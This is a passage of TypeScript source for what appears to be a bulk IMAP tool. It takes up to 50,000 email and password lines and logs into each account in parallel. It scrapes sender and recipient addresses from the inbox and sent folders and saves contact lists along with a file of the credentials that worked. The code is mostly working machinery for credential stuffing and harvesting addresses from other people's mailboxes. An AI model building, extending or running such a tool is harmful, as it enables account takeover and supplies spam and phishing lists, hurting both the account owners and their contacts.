          .replace(/^\*\s+SEARCH\s*/i, '')
          .trim()
          .split(/\s+/)
          .filter((x) => /^\d+$/.test(x))
          .map((x) => Number(x))
          .filter((u) => u > folderResumeUid)
          .sort((a, b) => a - b);

        if (uids.length === 0) continue;

        if (params.maxMsgsPerFolder > 0 && uids.length > params.maxMsgsPerFolder) {
          hasMore = true;
          uids = uids.slice(0, params.maxMsgsPerFolder);
        }

        let folderMaxUid = folderResumeUid;
        const chunkSize = 150;
        for (let i = 0; i < uids.length; i += chunkSize) {
          if (params.signal?.aborted) {
            hasMore = true;
            break;
          }
          const chunk = uids.slice(i, i + chunkSize);
          const uidSet = chunk.join(',');
          const fetchRes = await client.command(
            `UID FETCH ${uidSet} (BODY.PEEK[HEADER.FIELDS (FROM TO CC REPLY-TO)])`,
            timeoutMs
          );
          if (!fetchRes.ok) continue;

          const fetchLineUids = fetchRes.lines
            .filter((line) => /\{\d+\}$/.test(line))
            .map((line) => {
              const uidMatch = line.match(/\bUID\s+(\d+)\b/i);
              return uidMatch ? Number(uidMatch[1]) : 0;
            });

          for (let litIdx = 0; litIdx < fetchRes.literals.length; litIdx++) {
            const hdrBlock = fetchRes.literals[litIdx];
            const parsedUid = fetchLineUids[litIdx];
            const msgUid = parsedUid > 0 ? parsedUid : chunk[litIdx] || chunk[chunk.length - 1] || 0;
            if (msgUid > folderMaxUid) folderMaxUid = msgUid;
            if (msgUid > maxUidObserved) maxUidObserved = msgUid;
            totalMsgsScanned++;

            const found = parseAddressesFromHeaderBlock(hdrBlock);
            for (const item of found) {
              const norm = params.lowercaseEmails ? item.email.toLowerCase() : item.email;
              if (norm.toLowerCase() === selfLower) continue;
              const dom = norm.toLowerCase().split('@').pop() || '';
              if (filterClean && !dom.includes(filterClean)) continue;
              const key = norm.toLowerCase();
              const existing = extractedMap.get(key);
              if (!existing) {
                extractedMap.set(key, {
                  email: norm,
                  name: item.name,
                  domain: dom,
                  folder,
                  uid: msgUid,
                });
              } else if (!existing.name && item.name) {
                existing.name = item.name;
              }
            }
          }
          const highestInChunk = chunk[chunk.length - 1] || 0;
          if (highestInChunk > folderMaxUid) folderMaxUid = highestInChunk;
          if (highestInChunk > maxUidObserved) maxUidObserved = highestInChunk;
        }
        nextFolderUids[folder] = folderMaxUid;
      } catch {
        continue;
      }
    }
  } finally {
    await client.close();
  }

  const detailedContacts = Array.from(extractedMap.values());
  const pairs = detailedContacts.map((c) => ({ email: c.email, name: c.name }));
  const folderSummary = scannedFolders.length > 0 ? scannedFolders.join(', ') : 'No readable folders';
  const detail = `Login OK | Folders: ${folderSummary} | Scanned ${totalMsgsScanned} msgs -> ${pairs.length} contacts (Last UID: ${maxUidObserved})`;
  return {
    ok: true,
    serverUsed: connectedHost,
    detail,
    foundCount: pairs.length,
    lastUid: maxUidObserved,
    folderUids: nextFolderUids,
    hasMore,
    pairs,
    detailedContacts,
  };
}

export type ImapExtractStreamEvent =
  | { type: 'start'; total: number }
  | {
      type: 'account_done';
      done: number;
      total: number;
      okAccs: number;
      failAccs: number;
      totalUnique: number;
      namedTotal: number;
      logRow: {
        status: 'OK' | 'FAIL';
        account: string;
        server: string;
        found: number;
        detail: string;
        raw: string;
      };
      newContacts: Array<{ idx: number; email: string; name: string; domain: string }>;
    }
  | {
      type: 'complete';
      aborted: boolean;
      done: number;
      total: number;
      okAccs: number;
      failAccs: number;
      validImapRawLines: string[];
      contacts: Array<{ email: string; name: string; domain: string }>;
      savedFiles: GeneratedReportFile[];
      reportPayloads: Array<{ filename: string; content: string }>;
      desktopMirrored: boolean;
      desktopFolder?: string;
      desktopError?: string;
    };

export async function runImapContactExtractStream(params: {
  accountLines: string[];
  folderMode: 'BOTH' | 'INBOX' | 'SENT';
  maxMsgsPerFolder: number;
  workers: number;
  domainFilter: string;
  lowercaseEmails: boolean;
  autosave: boolean;
  signal?: AbortSignal;
  onEvent: (ev: ImapExtractStreamEvent) => void;
}): Promise<void> {
  const cleanAccounts = params.accountLines
    .map((l) => l.trim())
    .filter((l) => Boolean(l) && !l.startsWith('#'))
    .slice(0, 50000);
  const total = cleanAccounts.length;
  const workers = Math.max(1, Math.min(15, Number(params.workers) || 6));
  const maxMsgs = Math.max(0, Math.min(100000, Number(params.maxMsgsPerFolder) || 10000));

  params.onEvent({ type: 'start', total });

  let cursor = 0;
  let done = 0;
  let okAccs = 0;
  let failAccs = 0;
  const validImapRawLines: string[] = [];
  const seenEmails = new Set<string>();
  const allContacts: Array<{ email: string; name: string; domain: string }> = [];
  const statusCsvRows: string[] = [
    'login_status,account,imap_server,contacts_found,detail,raw_line',
  ];

  const workerLoop = async () => {
    while (true) {
      if (params.signal?.aborted) break;
      const idx = cursor++;
      if (idx >= total) break;
      const rawAcc = cleanAccounts[idx];
      const parsed = parseImapAccountLine(rawAcc);

      let ok = false;
      let account = rawAcc.slice(0, 45);
      let server = '-';
      let found = 0;
      let detail = 'Bad format (expected email|password or host|email|password)';
      let pairs: Array<{ email: string; name: string }> = [];

      if (parsed) {
        account = parsed.email;
        const res = await fetchSingleImapAccountContacts({
          emailAddr: parsed.email,
          password: parsed.password,
          customHost: parsed.customHost,
          folderMode: params.folderMode,
          maxMsgsPerFolder: maxMsgs,
          timeoutSec: 15,
          domainFilter: params.domainFilter,
          lowercaseEmails: params.lowercaseEmails,
          signal: params.signal,
        });
        ok = res.ok;
        server = res.serverUsed;
        found = res.foundCount;
        detail = res.detail;
        pairs = res.pairs;
      }

      if (params.signal?.aborted) break;

      done++;
      if (ok) {
        okAccs++;
        validImapRawLines.push(rawAcc);
      } else {
        failAccs++;
      }

      statusCsvRows.push(
        [
          ok ? 'OK' : 'FAIL',
          csvSafeCell(account),
          csvSafeCell(server),
          String(found),
          csvSafeCell(detail),
          csvSafeCell(rawAcc),
        ].join(',')
      );

      const newContacts: Array<{ idx: number; email: string; name: string; domain: string }> = [];
      for (const p of pairs) {
        if (!seenEmails.has(p.email)) {
          seenEmails.add(p.email);
          const dom = p.email.includes('@') ? p.email.split('@').pop() || '' : '';
          const entry = { email: p.email, name: p.name, domain: dom };
          allContacts.push(entry);
          newContacts.push({
            idx: allContacts.length,
            email: entry.email,
            name: entry.name || '-',
            domain: dom,
          });
        }
      }

      const namedTotal = allContacts.filter((c) => Boolean(c.name)).length;
      params.onEvent({
        type: 'account_done',
        done,
        total,
        okAccs,
        failAccs,
        totalUnique: allContacts.length,
        namedTotal,
        logRow: {
          status: ok ? 'OK' : 'FAIL',
          account,
          server,
          found,
          detail,
          raw: rawAcc,
        },
        newContacts,
      });
    }
  };

  await Promise.all(
    Array.from({ length: Math.min(workers, Math.max(1, total)) }, () => workerLoop())
  );

  const ts = makeTimestamp();
  const emailsTxt = allContacts.map((c) => c.email).join('\n') + (allContacts.length ? '\n' : '');
  const contactsCsv =
    ['email,name,domain']
      .concat(allContacts.map((c) => [csvSafeCell(c.email), csvSafeCell(c.name), csvSafeCell(c.domain)].join(',')))
      .join('\n') + '\n';
  const statusCsv = statusCsvRows.join('\n') + '\n';
  const validImapTxt =
    validImapRawLines.join('\n') + (validImapRawLines.length ? '\n' : '');

  const reportPayloads: Array<{ filename: string; content: string }> = [
    { filename: `imap_extracted_emails_${ts}.txt`, content: emailsTxt },
    { filename: `imap_extracted_contacts_${ts}.csv`, content: contactsCsv },
    { filename: `imap_account_status_${ts}.csv`, content: statusCsv },
  ];
  if (validImapRawLines.length > 0) {
    reportPayloads.push({ filename: `mh_it_valid_imap_${ts}.txt`, content: validImapTxt });
  }

  let savedFiles: GeneratedReportFile[] = [];
  let desktopMirrored = false;
  let desktopFolder: string | undefined;
  let desktopError: string | undefined;

  if (params.autosave) {
    const saveRes = await saveReportFilesToWorkspaceAndDesktop(reportPayloads, true);
    savedFiles = saveRes.savedFiles;
    desktopMirrored = saveRes.desktopMirrored;
    desktopFolder = saveRes.desktopFolder;
    desktopError = saveRes.desktopError;

    addHistoryLog({
      category: 'security',
      action: `MH.it IMAP Extract (${okAccs}/${done} OK · ${allContacts.length} Contacts)`,
      detail: `Saved ${savedFiles.length} report file(s) to ${REPORTS_SUBDIR}${
        desktopMirrored ? ` & Desktop (${desktopFolder})` : ''
      }`,
      status: okAccs > 0 ? 'success' : 'warning',
    });
  }

  params.onEvent({
    type: 'complete',
    aborted: Boolean(params.signal?.aborted),
    done,
    total,
    okAccs,
    failAccs,
    validImapRawLines,
    contacts: allContacts,
    savedFiles,
    reportPayloads,
    desktopMirrored,
    desktopFolder,
    desktopError,
  });
}
